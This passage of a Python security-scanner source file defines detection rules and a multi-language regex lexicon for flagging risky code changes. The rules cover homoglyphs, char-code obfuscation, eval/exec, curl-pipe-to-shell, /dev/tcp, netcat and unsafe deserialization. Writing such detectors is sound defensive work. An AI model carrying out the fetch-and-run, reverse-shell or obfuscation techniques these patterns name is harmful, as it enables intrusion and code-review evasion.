        "positive_example": {"line": "is_ad\u200bmin = True"},
    },
    {
        "id": "obf.homoglyph_identifier",
        "family": "OBFUSCATION",
        "what": "Token that mixes Latin letters with Cyrillic or Greek letters (Unicode TR39 mixed script)",
        "why_risky": "Homoglyph attack (CVE-2021-42694): a lookalike function or variable shadows the trusted one",
        "language_agnostic_how": "Unicode aware word token regex with two lookaheads; pure non Latin words never match",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["pure Cyrillic word in a localisation string", "a lone Greek letter used as a math variable"],
        "source": [SRC_CVE_HOMO, SRC_TR39, SRC_TROJAN],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "line_regex",
            "regex": r"\b(?=\w*[A-Za-z])(?=\w*[\u0370-\u03ff\u0400-\u04ff])\w+\b",
        },
        "positive_example": {"line": "def p\u0430ypal_login(user):"},
    },
    {
        "id": "obf.escape_heavy_string",
        "family": "OBFUSCATION",
        "what": "20+ consecutive escape sequences (\\uNNNN, \\xNN, octal, %NN, HTML entities)",
        "why_risky": "Encodes readable strings (URLs, commands) to evade grep and review",
        "language_agnostic_how": "Escape syntaxes shared by most languages and markup",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["one accented char escaped as \\u00e9", "URL with a few %20"],
        "source": [SRC_ATTACK_T1027],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "line_regex",
            "regex": r"(?:\\u[0-9a-fA-F]{4}|\\x[0-9a-fA-F]{2}|\\[0-7]{3}|%[0-9a-fA-F]{2}|&#x?[0-9a-fA-F]{2,6};){20,}",
        },
        "positive_example": {"line": "u = \"" + r"\u0068" * 24 + "\""},
    },
    {
        "id": "obf.charcode_assembly",
        "family": "OBFUSCATION",
        "what": "Strings assembled from character codes: String.fromCharCode with 16+ args, chained chr() concatenation, [char] arithmetic, -join of int arrays",
        "why_risky": "Classic JS, Python, PowerShell and VBA obfuscation to hide eval targets",
        "language_agnostic_how": "Small cross language lexicon of char code builders",
        "fields_needed": ["path", "added_line"],
        "benign_twins": ["String.fromCharCode(65) single call"],
        "source": [SRC_ATTACK_T1027],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "line_regex",
            "regex": r"(String\.fromCharCode\s*\(\s*\d+\s*(,\s*\d+\s*){15,}|\bchrw?\(\s*\d+\s*\)\s*(\.|\+|&)\s*chrw?\(|\[char\]\s*\d+\s*\+\s*\[char\]|-join\s*\(?\s*\(?\s*\d+\s*,\s*\d+)",
        },
        "positive_example": {"line": "s = chr(101) + chr(118) + chr(97) + chr(108)"},
    },

    # ======================= DANGEROUS_CALL =======================
    {
        "id": "danger.dynamic_exec_added",
        "family": "DANGEROUS_CALL",
        "what": "New dynamic code execution primitive introduced (eval, exec, new Function, ScriptEngine, Invoke-Expression, dlopen, Assembly.Load, instance_eval)",
        "why_risky": "Turns data into code (CWE-95); a favourite backdoor and injection sink",
        "language_agnostic_how": "Language chosen by file extension only (or shebang), then token regexes from DANGEROUS_CALL_LEXICON[lang]['dynamic_exec'] on added lines; fire only when the token count in the file increases (added minus removed)",
        "fields_needed": ["path", "language_by_extension", "added_lines", "removed_lines", "token_hits_delta"],
        "benign_twins": ["model.eval() in PyTorch", "ast.literal_eval(x)", "Perl eval { } exception block"],
        "source": [SRC_CWE95, SRC_SEMGREP_RULES, SRC_ATTACK_T1059],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "lexicon", "category": "dynamic_exec"},
    },
    {
        "id": "danger.process_spawn_added",
        "family": "DANGEROUS_CALL",
        "what": "New OS command or process spawn primitive introduced (system, popen, subprocess, Runtime.exec, ProcessBuilder, child_process, os/exec, Process.Start, backticks, shell_exec, Start-Process, curl pipe sh)",
        "why_risky": "Command injection sink (CWE-78) and a direct way to run payloads",
        "language_agnostic_how": "Extension selected lexicon, category process_spawn, token delta on the diff",
        "fields_needed": ["path", "language_by_extension", "added_lines", "removed_lines", "token_hits_delta"],
        "benign_twins": ["regex.exec(str) in JS", "PDO $db->exec($sql) in PHP", "std::filesystem in C++"],
        "source": [SRC_CWE78, SRC_OWASP_CMDI, SRC_SEMGREP_RULES],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "lexicon", "category": "process_spawn"},
    },
    {
        "id": "danger.unsafe_deserialize_added",
        "family": "DANGEROUS_CALL",
        "what": "New unsafe deserialization call (pickle.loads, yaml.load without SafeLoader, Marshal.load, unserialize, ObjectInputStream, BinaryFormatter, TypeNameHandling.All)",
        "why_risky": "Deserializing untrusted data leads to RCE (CWE-502)",
        "language_agnostic_how": "Extension selected lexicon, category unsafe_deserialize; safe variants excluded with negative lookaheads in the token regex",
        "fields_needed": ["path", "language_by_extension", "added_lines", "removed_lines"],
        "benign_twins": ["yaml.safe_load(f)", "yaml.load(f, Loader=yaml.SafeLoader)", "JSON.parse in JS"],
        "source": [SRC_CWE502, SRC_OWASP_DESER, SRC_PY_PICKLE, SRC_PYYAML, SRC_RUBY_MARSHAL, SRC_PHP_UNSER, SRC_BINFMT],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "lexicon", "category": "unsafe_deserialize"},
    },
    {
        "id": "danger.network_egress_added",
        "family": "DANGEROUS_CALL",
        "what": "New network egress primitive (HTTP clients, raw sockets, curl/wget/nc, WebClient, Invoke-WebRequest) in a file or module that had none",
        "why_risky": "Exfiltration or C2 channel (ATT&CK T1071); especially suspicious in build scripts, install hooks, tests and libraries with no prior network use",
        "language_agnostic_how": "Extension selected lexicon, category network_egress; fire when file baseline network token count was zero, weight up for build or install paths",
        "fields_needed": ["path", "language_by_extension", "added_lines", "file_network_baseline", "path_class"],
        "benign_twins": ["HTTP client added to an existing API client module that already makes calls"],
        "source": [SRC_ATTACK_T1071, SRC_SEMGREP_RULES],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "lexicon", "category": "network_egress"},
    },
    {
        "id": "danger.call_in_build_context",
        "family": "DANGEROUS_CALL",
        "what": "Any dynamic_exec, process_spawn or network_egress hit inside a build, install or CI file (build.rs, setup.py, install hooks, CI paths)",
        "why_risky": "Code that runs at install or build time with developer and CI privileges",
        "language_agnostic_how": "Join of lexicon hits with supply chain path classes",
        "fields_needed": ["path", "lexicon_hits", "path_class"],
        "benign_twins": ["setup.py reading its own README via open() (no exec or network)"],
        "source": [SRC_ATTACK_T1195, SRC_CARGO_BUILD],
        "rule_style": False,
    },

    # ======================= BEHAVIOUR =======================
    {
        "id": "behav.author_new_path_area",
        "family": "BEHAVIOUR",
        "what": "Author modifies a directory subtree (top 2 path segments) they have never touched in this repo",
        "why_risky": "Compromised accounts and insiders reach into areas outside their normal remit",
        "language_agnostic_how": "Path prefixes only",
        "fields_needed": ["author_id", "paths", "author_path_prefix_history (rolling 180 days)", "repo_path_prefix_owners"],
        "features": ["novel_prefix_count", "novel_prefix_ratio = novel / total prefixes in change", "prefix_sensitivity (security, auth, ci, deploy, crypto paths)", "author_tenure_days", "prefix_owner_overlap with CODEOWNERS"],
        "benign_twins": ["new hire's first weeks (low tenure, expected novelty)", "repo wide rename or formatting change touching every directory"],
        "source": [SRC_INSIDER_CERT, SRC_SOLARWINDS],
        "rule_style": False,
    },
    {
        "id": "behav.unusual_commit_hour",
        "family": "BEHAVIOUR",
        "what": "Commit or push at an hour of week that is rare for this author",
        "why_risky": "Stolen credentials are often used outside the owner's working pattern",
        "language_agnostic_how": "Timestamps only. Use push time from the server (author dates are forgeable) and author timezone offset",
        "fields_needed": ["author_id", "push_time_utc", "author_date", "committer_date", "tz_offset"],
        "features": ["hour_of_week_probability under per author smoothed histogram (168 bins, Laplace prior from repo)", "author_vs_committer_date_gap", "tz_offset_changed_vs_author_mode"],
        "benign_twins": ["release crunch or on call fix at night (corroborate with incident or release tags)", "author travelling (tz offset changed consistently over several days)"],
        "source": [SRC_INSIDER_CERT],
        "rule_style": False,
    },
    {
        "id": "behav.large_deletion",
        "family": "BEHAVIOUR",
        "what": "Lines or files deleted far above the author and repo baseline",
        "why_risky": "Sabotage, evidence removal, or removal of security controls hidden in bulk",
        "language_agnostic_how": "Diff stats only",
        "fields_needed": ["lines_deleted", "files_deleted", "lines_added", "author_id", "repo_id"],
        "features": ["robust z of log(lines_deleted) vs author (median and MAD)", "robust z vs repo", "delete_add_ratio", "deleted_paths_sensitivity"],
        "benign_twins": ["removal of a vendored directory or generated code", "dead feature cleanup announced in an issue"],
        "source": [SRC_ATTACK_T1565, SRC_INSIDER_CERT],
        "rule_style": False,
    },
    {
        "id": "behav.binary_blob_added",
        "family": "BEHAVIOUR",
        "what": "Executable, library, archive or compiled artifact added to the repo outside LFS",
        "why_risky": "Unreviewable content: backdoored binaries, payload archives (xz backdoor hid payloads in test files)",
        "language_agnostic_how": "Extension regex plus NUL byte or magic bytes check on content",
        "fields_needed": ["path", "change_type", "size_bytes", "has_nul_byte", "magic_bytes", "lfs_pointer"],
        "features": ["is_executable_format", "size_vs_repo_binary_baseline", "under_test_path", "author_binary_history"],
        "benign_twins": ["images and fonts under assets/", "small zip fixture under tests/ (down ranked, not suppressed)"],
        "source": [SRC_XZ, SRC_GIT_LFS],
        "rule_style": True,
        "flags": ["IGNORECASE"],
        "match": {
            "kind": "path_line",
            "path_regex": r"\.(exe|dll|so(\.\d+)*|dylib|bin|jar|war|ear|class|pyc|pyd|o|obj|a|lib|node|wasm|msi|dmg|pkg|apk|ipa|deb|rpm|zip|tgz|gz|xz|bz2|7z|rar|cab|scr|sys)$",
            "change_type": "added",
        },
        "positive_example": {"path": "tools/helper.exe", "change_type": "added"},
    },
    {
        "id": "behav.history_rewrite",
        "family": "BEHAVIOUR",
        "what": "Force push or other non fast forward update to a shared branch, or tag moved",
        "why_risky": "Erases reviewed history or swaps released code",
        "language_agnostic_how": "Push event metadata (forced flag, before sha not ancestor of after sha)",
        "fields_needed": ["ref", "before_sha", "after_sha", "forced", "pusher", "is_default_or_protected_branch"],
        "features": ["forced_on_shared_branch", "commits_dropped", "tag_moved", "pusher_force_push_history"],
        "benign_twins": ["force push to a personal feature branch before merge"],
        "source": [SRC_GH_FORCEPUSH, SRC_GH_RULESETS],
        "rule_style": False,
    },
    {
        "id": "behav.governance_file_change",
        "family": "BEHAVIOUR",
        "what": "Change to CODEOWNERS, repo settings, rulesets, branch protection as code, or security scanner allowlists and baselines",
        "why_risky": "Removes required reviewers or silences scanners ahead of a malicious change",
        "language_agnostic_how": "Path regex only",
        "fields_needed": ["path", "author_id", "removed_lines"],
        "features": ["owner_lines_removed", "author_removed_self_from_review_requirement", "scanner_ignore_entries_added"],
        "benign_twins": ["README.md edit", "team rename in CODEOWNERS (lines changed, owner count unchanged)"],
        "source": [SRC_GH_CODEOWNERS, SRC_GH_RULESETS],
        "rule_style": True,
        "flags": [],
        "match": {
            "kind": "path_line",
            "path_regex": r"(^|/)(CODEOWNERS|OWNERS|\.github/settings\.ya?ml|\.github/rulesets/.+|\.github/dependabot\.ya?ml|renovate\.json5?|\.gitleaks\.toml|\.gitleaksignore|\.secrets\.baseline|\.trufflehogignore|\.semgrepignore|\.snyk|\.trivyignore|\.checkov\.ya?ml|\.bandit|\.pre-commit-config\.yaml|SECURITY\.md|branch[-_]protection[^/]*\.(tf|ya?ml|json))$",
        },
        "positive_example": {"path": ".github/CODEOWNERS"},
    },
    {
        "id": "behav.tests_deleted_with_logic_change",
        "family": "BEHAVIOUR",
        "what": "Test files deleted (not moved) in the same change that modifies non test code",
        "why_risky": "Removing the test that would catch the change; also hides behaviour changes from CI",
        "language_agnostic_how": "Path classes only: TEST_PATH_RE, basenames used to detect moves",
        "fields_needed": ["deleted_paths", "added_paths", "modified_paths", "assertion_like_lines_removed"],
        "features": ["test_files_deleted_not_renamed", "non_test_files_modified", "assert_token_delta (assert, expect, should, Assert., check)"],
        "benign_twins": ["tests moved to a new folder", "test for a removed feature deleted together with the feature"],
        "source": [SRC_OSSF_SCORECARD, SRC_INSIDER_CERT],
        "rule_style": True,
        "flags": [],
        "match": {"kind": "test_deletion"},
        "positive_example": {"deleted_paths": ["tests/test_auth.py"], "added_paths": [], "modified_paths": ["src/auth.py"]},
    },
    {
        "id": "behav.identity_mismatch",
        "family": "BEHAVIOUR",
        "what": "Author email, committer identity, signing key or signature status differs from the author's usual pattern",
        "why_risky": "Spoofed authorship is trivial in git; unsigned commits from a usually signing author are suspicious",
        "language_agnostic_how": "Commit metadata only",
        "fields_needed": ["author_email", "committer_email", "pusher_account", "signature_key_id", "signature_verified"],
        "features": ["author_ne_pusher", "new_email_for_account", "signing_key_changed", "was_signed_now_unsigned"],
        "benign_twins": ["web UI commits signed by the platform key", "key rotation announced"],
        "source": [SRC_INSIDER_CERT],
        "rule_style": False,
    },
    {
        "id": "behav.dormant_author_returns",
        "family": "BEHAVIOUR",
        "what": "Account with no activity for 90+ days pushes to a sensitive path",
        "why_risky": "Dormant accounts are prime targets for takeover",
        "language_agnostic_how": "Activity timestamps and path classes",
        "fields_needed": ["author_id", "last_activity", "paths"],
        "features": ["days_since_last_activity", "sensitive_path_touched", "first_action_is_ci_or_governance"],
        "benign_twins": ["returning from leave and fixing a doc"],
        "source": [SRC_INSIDER_CERT],
        "rule_style": False,
    },
]

# ---------------------------------------------------------------------------
# DANGEROUS_CALL_LEXICON
# language -> extensions, shebang hints, and token regexes per category.
# Tokens are regexes applied to added lines; no parsing. (?i) marks case
# insensitive tokens (PowerShell). Lookbehinds exclude method calls on other
# objects (.eval, ->exec) where that is the common benign twin.
# ---------------------------------------------------------------------------

DANGEROUS_CALL_LEXICON = {
    "python": {
        "extensions": [".py", ".pyw", ".pyi", ".pyx"],
        "shebang": ["python"],
        "dynamic_exec": [
            r"(?<![.\w])eval\s*\(",
            r"(?<![.\w])exec\s*\(",
            r"(?<![.\w])compile\s*\([^)]*[\"'](exec|eval)[\"']",
            r"\b__import__\s*\(",
            r"\bimportlib\.import_module\s*\(",
            r"\bctypes\.(CDLL|WinDLL|cdll|windll)\b",
        ],
        "process_spawn": [
            r"\bos\.(system|popen|exec[lv]p?e?|spawn[lv]p?e?|posix_spawnp?)\s*\(",
            r"\bsubprocess\.(run|call|check_call|check_output|Popen|getoutput|getstatusoutput)\s*\(",
            r"\bpty\.spawn\s*\(",
            r"\bshell\s*=\s*True\b",
            r"\basyncio\.create_subprocess_(shell|exec)\s*\(",
        ],
        "unsafe_deserialize": [
            r"\b(c?[Pp]ickle|_pickle|dill|cloudpickle|joblib)\.loads?\s*\(",
            r"\bmarshal\.loads?\s*\(",
            r"\byaml\.(load|load_all)\s*\((?![^)]*Loader\s*=\s*(yaml\.)?(Safe|CSafe)Loader)",
            r"\byaml\.(unsafe_load|full_load)\s*\(",
            r"\bjsonpickle\.decode\s*\(",
            r"\bshelve\.open\s*\(",
            r"\btorch\.load\s*\((?![^)]*weights_only\s*=\s*True)",
        ],
        "network_egress": [
            r"\b(requests|httpx|aiohttp)\.(get|post|put|patch|delete|request|ClientSession|Client|AsyncClient)\b",
            r"\burllib\.request\.(urlopen|Request)\s*\(|(?<![.\w])urlopen\s*\(",
            r"\bsocket\.(socket|create_connection)\s*\(",
            r"\bhttp\.client\.HTTPS?Connection\s*\(",
            r"\b(ftplib\.FTP|smtplib\.SMTP|paramiko\.SSHClient|telnetlib\.Telnet)\b",
        ],
    },
    "javascript_typescript": {
        "extensions": [".js", ".mjs", ".cjs", ".jsx", ".ts", ".mts", ".cts", ".tsx", ".vue", ".svelte"],
        "shebang": ["node", "deno", "bun"],
        "dynamic_exec": [
            r"(?<![.\w$])eval\s*\(",
            r"\bnew\s+Function\s*\(",
            r"\bset(Timeout|Interval)\s*\(\s*[\"'`]",
            r"\bvm\.(runIn\w*Context|Script|compileFunction|SourceTextModule)\b",
            r"(?<![.\w$])import\s*\(\s*[^\"'`\s)]",
            r"(?<![.\w$])require\s*\(\s*[^\"'`\s)]",
        ],
        "process_spawn": [
            r"\brequire\s*\(\s*[\"'](node:)?child_process[\"']\s*\)",
            r"\bfrom\s+[\"'](node:)?child_process[\"']",
            r"\b(child_process|cp|childProcess)\.(exec|execSync|execFile|execFileSync|spawn|spawnSync|fork)\s*\(",
            r"(?<![.\w$])(execSync|execFileSync|spawnSync|execFile)\s*\(",
            r"\b(Deno\.(run|Command)|Bun\.(spawn|spawnSync))\b",
            r"\bshelljs\b|\bexeca\s*\(",
        ],
        "unsafe_deserialize": [
            r"\b(node-serialize|funcster|cryo)\b",
            r"(?<![.\w$])unserialize\s*\(",
            r"\byaml\.load\s*\((?![^)]*schema\s*:\s*(yaml\.)?(FAILSAFE|JSON|CORE)_SCHEMA)",
            r"\bv8\.deserialize\s*\(",
        ],
        "network_egress": [
            r"(?<![.\w$])fetch\s*\(",
            r"\baxios(\.(get|post|put|patch|delete|request|create))?\s*\(",
            r"\b(https?|net|tls|dgram|http2)\.(request|get|connect|createConnection|createSocket)\s*\(",
            r"\bnew\s+(XMLHttpRequest|WebSocket|EventSource)\s*\(",
            r"\bnavigator\.sendBeacon\s*\(",
            r"\b(got|superagent|needle|node-fetch|undici)\b",
        ],
    },
    "java": {
        "extensions": [".java", ".jsp", ".jspx"],
        "shebang": [],
        "dynamic_exec": [
            r"\bScriptEngineManager\b|\.getEngineByName\s*\(",
            r"\bClass\.forName\s*\(",
            r"\.(getMethod|getDeclaredMethod)\s*\(",
            r"\bdefineClass\s*\(|\bURLClassLoader\b",
            r"\bSystem\.load(Library)?\s*\(",
            r"\bSpelExpressionParser\b|\bOgnl\.(getValue|parseExpression)\b|\bMVEL\.eval\b",
        ],
        "process_spawn": [
            r"\bRuntime\.getRuntime\s*\(\s*\)\s*\.exec\s*\(",
            r"\bnew\s+ProcessBuilder\s*\(",
        ],
        "unsafe_deserialize": [
            r"\bnew\s+ObjectInputStream\s*\(",
            r"\.readObject\s*\(\s*\)",
            r"\bXMLDecoder\b",
            r"\.fromXML\s*\(",
            r"\b(enableDefaultTyping|activateDefaultTyping)\s*\(",
            r"\bnew\s+Yaml\s*\(\s*\)",
            r"\bSerializationUtils\.deserialize\s*\(",
        ],
        "network_egress": [
            r"\bnew\s+(java\.net\.)?(URL|Socket|ServerSocket|DatagramSocket)\s*\(",
            r"\.openConnection\s*\(",
            r"\bHttpClient\.(newHttpClient|newBuilder)\s*\(",
            r"\b(OkHttpClient|RestTemplate|WebClient|CloseableHttpClient)\b",
        ],
    },
    "kotlin": {
        "extensions": [".kt", ".kts"],
        "shebang": ["kotlin"],
        "dynamic_exec": [
            r"\bScriptEngineManager\b",
            r"\bClass\.forName\s*\(",
            r"::class\.java\.(getMethod|getDeclaredMethod)\s*\(",
            r"\bSystem\.load(Library)?\s*\(",
        ],
        "process_spawn": [
            r"\bRuntime\.getRuntime\s*\(\s*\)\s*\.exec\s*\(",
            r"\bProcessBuilder\s*\(",
        ],
        "unsafe_deserialize": [
            r"\bObjectInputStream\s*\(",
            r"\.readObject\s*\(\s*\)",
        ],
        "network_egress": [
            r"\bURL\s*\([^)]*\)\s*\.(openConnection|readText|openStream)\s*\(",
            r"\b(OkHttpClient|HttpClient)\s*[({]",
            r"\bSocket\s*\(",
        ],
    },
    "scala": {
        "extensions": [".scala", ".sc"],
        "shebang": ["scala"],
        "dynamic_exec": [
            r"\bmkToolBox\s*\(|\bToolBox\b",
            r"\bClass\.forName\s*\(",
            r"\bIMain\b|\bscala\.tools\.nsc\.interpreter\b",
        ],
        "process_spawn": [
            r"\bimport\s+scala\.sys\.process\b",
            r"[\"']\s*\.\s*!{1,2}",
            r"\bProcess\s*\(\s*(Seq|List|[\"'])",
            r"\bRuntime\.getRuntime\s*\(\s*\)\s*\.exec\s*\(",
        ],
        "unsafe_deserialize": [
            r"\bObjectInputStream\s*\(",
            r"\.readObject\s*\(\s*\)",
        ],
        "network_egress": [
            r"\bSource\.fromURL\s*\(",
            r"\bnew\s+(java\.net\.)?(URL|Socket)\s*\(",
            r"\b(sttp\.client\w*|akka\.http|pekko\.http)\b",
        ],
    },
    "csharp": {
        "extensions": [".cs", ".csx", ".vb", ".fs", ".fsx", ".cshtml", ".razor"],
        "shebang": ["dotnet-script"],
        "dynamic_exec": [
            r"\bCSharpScript\.(EvaluateAsync|RunAsync|Create)\b",
            r"\bAssembly\.(Load|LoadFrom|LoadFile|UnsafeLoadFrom)\s*\(",
            r"\bActivator\.CreateInstance\s*\(",
            r"\b(CodeDomProvider|CSharpCodeProvider)\b",
            r"\.InvokeMember\s*\(",
            r"\bMarshal\.GetDelegateForFunctionPointer\b",
        ],
        "process_spawn": [
            r"\bProcess\.Start\s*\(",
            r"\bnew\s+ProcessStartInfo\s*\(",
            r"\bUseShellExecute\s*=\s*true\b",
        ],
        "unsafe_deserialize": [
            r"\b(BinaryFormatter|SoapFormatter|NetDataContractSerializer|LosFormatter|ObjectStateFormatter)\b",
            r"\bTypeNameHandling\s*=\s*TypeNameHandling\.(All|Auto|Objects|Arrays)\b",
            r"\bJavaScriptSerializer\s*\(\s*new\s+SimpleTypeResolver",
        ],
        "network_egress": [
            r"\bnew\s+(HttpClient|WebClient|TcpClient|UdpClient|Socket)\s*\(",
            r"\bWebRequest\.Create\s*\(",
            r"\.(GetAsync|PostAsync|SendAsync|GetStringAsync|DownloadString|DownloadData|DownloadFile|UploadString|UploadData)\s*\(",
        ],
    },
    "go": {
        "extensions": [".go"],
        "shebang": [],
        "dynamic_exec": [
            r"\bplugin\.Open\s*\(",
            r"\.MethodByName\s*\(",
            r"\b(yaegi|goja|otto)\b",
            r"\bunsafe\.Pointer\b",
        ],
        "process_spawn": [
            r"\bexec\.Command(Context)?\s*\(",
            r"\bsyscall\.(Exec|ForkExec|StartProcess)\s*\(",
            r"\bos\.StartProcess\s*\(",
        ],
        "unsafe_deserialize": [
            r"\bgob\.NewDecoder\s*\(",
        ],
        "network_egress": [
            r"\bhttp\.(Get|Post|PostForm|Head|NewRequest(WithContext)?)\s*\(",
            r"\bnet\.(Dial|DialTimeout|DialTCP|DialUDP|DialIP|Listen)\s*\(",
            r"\bhttp\.Client\s*\{",
            r"\btls\.Dial\s*\(",
        ],
    },
    "ruby": {
        "extensions": [".rb", ".rake", ".gemspec", ".erb", ".ru"],
        "shebang": ["ruby"],
        "dynamic_exec": [
            r"(?<![.\w])eval\s*[(\"']",
            r"\b(instance_eval|class_eval|module_eval|instance_exec|class_exec)\b",
            r"\bbinding\.eval\b",
            r"\b(public_send|send|__send__)\s*\(\s*params",
            r"\.constantize\b",
        ],
        "process_spawn": [
            r"(?<![.\w])(system|exec|spawn)\s*(\(|[\"'`%])",
            r"`[^`\n]+`",
            r"%x[({\[|!]",
            r"\bIO\.popen\s*\(",
            r"\bOpen3\.(popen[23e]?|capture[23e]?|pipeline\w*)\s*\(",
            r"(?<![.\w])open\s*\(\s*[\"']\|",
            r"\bKernel\.(system|exec|spawn)\b",
        ],
        "unsafe_deserialize": [
            r"\bMarshal\.(load|restore)\s*\(",
            r"\b(YAML|Psych)\.(load|unsafe_load)\s*\(",
            r"\bOj\.load\s*\(",
            r"\bJSON\.load\s*\(",
        ],
        "network_egress": [
            r"\bNet::(HTTP|FTP|SMTP|Telnet)\b",
            r"\b(TCPSocket|UDPSocket)\.(new|open)\b",
            r"\bURI\.open\b|\bopen-uri\b",
            r"\b(HTTParty|Faraday|RestClient|Excon|Typhoeus)\b",
        ],
    },
    "php": {
        "extensions": [".php", ".phtml", ".php5", ".php7", ".phar", ".inc"],
        "shebang": ["php"],
        "dynamic_exec": [
            r"(?<![\w>:$])eval\s*\(",
            r"(?<![\w>:$])assert\s*\(\s*\$",
            r"\bcreate_function\s*\(",
            r"\bpreg_replace\s*\(\s*[\"'][^\"']*/[a-zA-Z]*e[a-zA-Z]*[\"']",
            r"\b(include|require)(_once)?\s*\(?\s*\$",
            r"\bcall_user_func(_array)?\s*\(\s*\$",
        ],
        "process_spawn": [
            r"(?<![\w>:$])(system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec)\s*\(",
            r"`[^`\n]*\$[^`\n]*`",
        ],
        "unsafe_deserialize": [
            r"(?<![\w>:$])unserialize\s*\(",
            r"\bphar://",
        ],
        "network_egress": [
            r"\b(curl_init|curl_exec|fsockopen|pfsockopen|stream_socket_client)\s*\(",
            r"\bfile_get_contents\s*\(\s*[\"']?(https?|ftp)://",
            r"\bfile_get_contents\s*\(\s*\$",
        ],
    },
    "rust": {
        "extensions": [".rs"],
        "shebang": [],
        "dynamic_exec": [
            r"\b(libloading::)?Library::new\s*\(",
            r"\bunsafe\s*\{",
            r"\btransmute\s*(::<[^>]*>)?\s*\(",
        ],
        "process_spawn": [
            r"\b(std::process::)?Command::new\s*\(",
            r"\bCommandExt\b",
        ],
        "unsafe_deserialize": [
            r"\bserde_pickle::(from_slice|from_reader)\b",
        ],
        "network_egress": [
            r"\breqwest::(get|Client|blocking)\b",
            r"\b(TcpStream|UdpSocket|TcpListener)::(connect|bind)\s*\(",
            r"\b(hyper|ureq|surf|isahc)::",
        ],
    },
    "shell": {
        "extensions": [".sh", ".bash", ".zsh", ".ksh", ".fish"],
        "shebang": ["sh", "bash", "zsh", "ksh", "dash", "fish"],
        "dynamic_exec": [
            r"(?<![\w-])eval\s",
            r"(?<![\w-])(source|\.)\s+<\(",
            r"\bbase64\s+(-d|--decode)\b[^|\n]*\|\s*(ba|z|da)?sh\b",
        ],
        "process_spawn": [
            r"\b(curl|wget)\b[^|\n]*\|\s*(sudo\s+)?(ba|z|da|k)?sh\b",
            r"\b(bash|sh|zsh)\s+-c\s",
            r"\b(nohup|setsid|disown)\b",
            r"\bchmod\s+(\+x|[0-7]?777)\b",
        ],
        "unsafe_deserialize": [],
        "network_egress": [
            r"\b(curl|wget|nc|ncat|netcat|socat|telnet|scp|rsync|ftp|sftp)\s",
            r"/dev/(tcp|udp)/",
        ],
    },
    "powershell": {
        "extensions": [".ps1", ".psm1", ".psd1"],
        "shebang": ["pwsh", "powershell"],
        "dynamic_exec": [
            r"(?i)\b(Invoke-Expression|iex)\b(?!-)",
            r"(?i)\[ScriptBlock\]::Create\s*\(",
            r"(?i)\bAdd-Type\b",
            r"(?i)\[(System\.)?Reflection\.Assembly\]::Load(File|From)?\s*\(",
            r"(?i)\s-(EncodedCommand|enc|ec)\s+[A-Za-z0-9+/=]{20,}",
        ],
        "process_spawn": [
            r"(?i)\bStart-Process\b",
            r"(?i)\b(Invoke-Command|Invoke-WmiMethod|Invoke-CimMethod)\b",
            r"(?i)\[(System\.)?Diagnostics\.Process\]::Start\s*\(",
            r"(?i)(^|[;|]\s*)&\s*\$\w+",
        ],
        "unsafe_deserialize": [
            r"(?i)\bImport-Clixml\b",
            r"(?i)\[(System\.)?Management\.Automation\.PSSerializer\]::Deserialize\b",
            r"(?i)\bBinaryFormatter\b",
        ],
        "network_egress": [
            r"(?i)\b(Invoke-WebRequest|Invoke-RestMethod|iwr|irm|Start-BitsTransfer)\b(?!-)",
            r"(?i)\bNew-Object\s+(System\.)?Net\.(WebClient|Sockets\.TcpClient)\b",
            r"(?i)\.(DownloadString|DownloadFile|DownloadData)\s*\(",
        ],
    },
    "c_cpp": {
        "extensions": [".c", ".h", ".cc", ".cpp", ".cxx", ".hpp", ".hh", ".hxx", ".m", ".mm"],
        "shebang": [],
        "dynamic_exec": [
            r"\bdlopen\s*\(",
            r"\bLoadLibrary(Ex)?[AW]?\s*\(",
            r"\b(dlsym|GetProcAddress)\s*\(",
            r"\bmprotect\s*\([^)]*PROT_EXEC|\bVirtualProtect\s*\(|\bVirtualAlloc\s*\([^)]*PAGE_EXECUTE",
        ],
        "process_spawn": [
            r"(?<![\w.>:])system\s*\(",
            r"(?<![\w.>:])_?popen\s*\(",
            r"\bexec(l|lp|le|v|vp|ve|vpe)\s*\(",
            r"\b(fork|vfork|posix_spawnp?)\s*\(",
            r"\b(CreateProcess[AW]?|ShellExecute(Ex)?[AW]?|WinExec)\s*\(",
        ],
        "unsafe_deserialize": [
            r"\bboost::archive::\w+_iarchive\b",
        ],
        "network_egress": [
            r"(?<![\w.>:])(socket|connect|getaddrinfo|gethostbyname)\s*\(",
            r"\bcurl_easy_(init|perform)\s*\(",
            r"\b(WSAStartup|InternetOpen[AW]?|WinHttpOpen|URLDownloadToFile[AW]?)\s*\(",
        ],
    },
    "perl": {
        "extensions": [".pl", ".pm", ".t", ".cgi"],
        "shebang": ["perl"],
        "dynamic_exec": [
            r"(?<![\w>:$])eval\s*[(\"'$]",
            r"\b(require|do)\s+\$",
        ],
        "process_spawn": [
            r"(?<![\w>:$])(system|exec)\s*[(\"']",
            r"`[^`\n]+`",
            r"\bqx\s*[({\[/|!]",
            r"(?<![\w>:$])open\s*\(\s*\w*\s*,\s*[\"'][^\"']*\|",
        ],
        "unsafe_deserialize": [
            r"\bStorable::(thaw|retrieve)\b|(?<![\w>:$])(thaw|retrieve)\s*\(",
            r"\bYAML::(Load|LoadFile)\b",
        ],
        "network_egress": [
            r"\bLWP::(UserAgent|Simple)\b",
            r"\bIO::Socket::(INET|SSL|IP)\b",
            r"\bHTTP::Tiny\b",
        ],
    },
    "lua": {
        "extensions": [".lua"],
        "shebang": ["lua", "luajit"],
        "dynamic_exec": [
            r"(?<![.:\w])(loadstring|load|dofile|loadfile)\s*\(",
        ],
        "process_spawn": [
            r"\bos\.execute\s*\(",
            r"\bio\.popen\s*\(",
        ],
        "unsafe_deserialize": [],
        "network_egress": [
            r"\bsocket\.(tcp|udp|connect)\b",
            r"\bhttp\.request\s*\(",
        ],
    },
}

# Positive sanity examples for the lexicon (each must fire).
DANGEROUS_CALL_EXAMPLES = [
    ("python", "dynamic_exec", "result = eval(user_expr)"),
    ("python", "process_spawn", "subprocess.run(cmd, shell=True)"),
    ("python", "unsafe_deserialize", "obj = pickle.loads(blob)"),
    ("python", "unsafe_deserialize", "cfg = yaml.load(fh)"),
